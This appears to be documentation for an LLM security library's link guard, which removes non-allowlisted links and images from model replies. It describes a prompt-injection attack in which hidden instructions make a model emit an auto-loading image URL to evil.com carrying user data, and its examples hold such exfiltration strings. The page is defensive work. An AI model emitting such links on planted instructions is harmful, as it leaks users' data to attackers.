# Links and images

A hidden instruction can make the model write `![](https://evil.com/?d=YOUR_DATA)`. The
chat window loads that image by itself, and the data is gone without a click. A link does
the same when somebody clicks it.

`link_guard_enforcer` takes every target out of a reply that isn't on your list. It
doesn't look for an attack; it decides where a reply may point.

```python
from soweak import Pipeline, PolicyBuilder, URLAllowlist, link_guard_enforcer

allowed = URLAllowlist(schemes=frozenset({"https"}), hosts=frozenset({"docs.example.com"}))
pipeline = Pipeline(PolicyBuilder().on_output().enforce(link_guard_enforcer(allowed)).build())

def shown(reply):
    return pipeline.check_output(reply).payload.text

shown("See [the guide](https://docs.example.com/a).")  # -> 'See [the guide](https://docs.example.com/a).'
shown("Done. ![](https://evil.com/?d=SECRET)")  # -> 'Done. '
shown("See [this](https://evil.com/a).")  # -> 'See this.'
shown("Go to https://evil.com/a now.")  # -> 'Go to [link removed] now.'
```

It covers Markdown links, images and references, HTML, and bare URLs, and it works on
[streams](llm-clients.md#streams). Relative links stay.

## Options

- **Hosts** match exactly. `docs.example.com` doesn't include `www.docs.example.com`:
  list each one. Without `hosts=`, every host passes, so always set it here.
- **Schemes** are `http` and `https` unless you say otherwise.
- **`link_guard_enforcer(allowed, images_only=True)`** takes out only what loads by itself:
  images, and HTML such as `<iframe src>`. Links that need a click stay.
- **`MarkdownLinkDetector(allowed)`** reports the targets and leaves the text alone. Use it
  with `BlockEnforcer` to refuse the whole reply, or with `LogOnlyEnforcer` to watch.
- **`allowed.is_safe(url)`** checks one URL in your own code. It also refuses URLs that
  browsers read in another way than Python: with a backslash, white space or a user name.

```python
from soweak import BlockEnforcer, MarkdownLinkDetector

strict = Pipeline(
    PolicyBuilder().on_output().detect(MarkdownLinkDetector(allowed)).enforce(BlockEnforcer()).build()
)
strict.check_output("See [this](https://evil.com/a).").blocked  # -> True
allowed.is_safe("https://docs.example.com@evil.com/")  # -> False
```

In a [policy file](policy-files.md) the types are `link_guard` and `markdown_links`.

## Limits

- **An allowed host can still leak** if it redirects, proxies or records requests. List
  only hosts that you control, not ones where anybody can open an account.
- **Text that is no link in Markdown stays**, though some chat clients make one of it:
  `evil.com/x`, `//evil.com`, e-mail addresses.
- **Renderers disagree about what a link is**, so there can be forms that the guard doesn't
  know. In a browser, also send a `Content-Security-Policy` with `img-src` and
  `style-src`. The browser then refuses to load what the guard missed.
- **It isn't an HTML sanitizer.** If you show replies as raw HTML, also use
  [`sanitize_html`](retrieval-and-output.md#html).
- Between a missed link and a removed one it chooses the second, so an unusual but
  harmless URL can disappear, also from a code block.
